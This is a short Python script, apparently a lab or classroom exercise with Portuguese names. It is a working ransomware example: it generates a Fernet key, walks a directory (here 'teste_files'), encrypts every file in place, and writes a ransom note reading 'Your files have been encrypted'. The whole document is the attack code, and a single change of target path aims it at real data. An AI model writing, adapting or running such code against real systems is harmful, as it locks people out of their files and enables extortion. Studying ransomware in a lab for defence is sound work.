from cryptography.fernet import Fernet
import os

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_criptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho_completo = os.path.join(raiz, nome)
            if nome != "lab_encrypt.py" and not nome.endswith(".key"):
                lista.append(caminho_completo)
    return lista

def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as file: 
        file.write("Seus arquivos foram criptografados.\n")
       
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("teste_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print('ransoware executado com sucesso!')

if __name__ == "__main__":
    main()
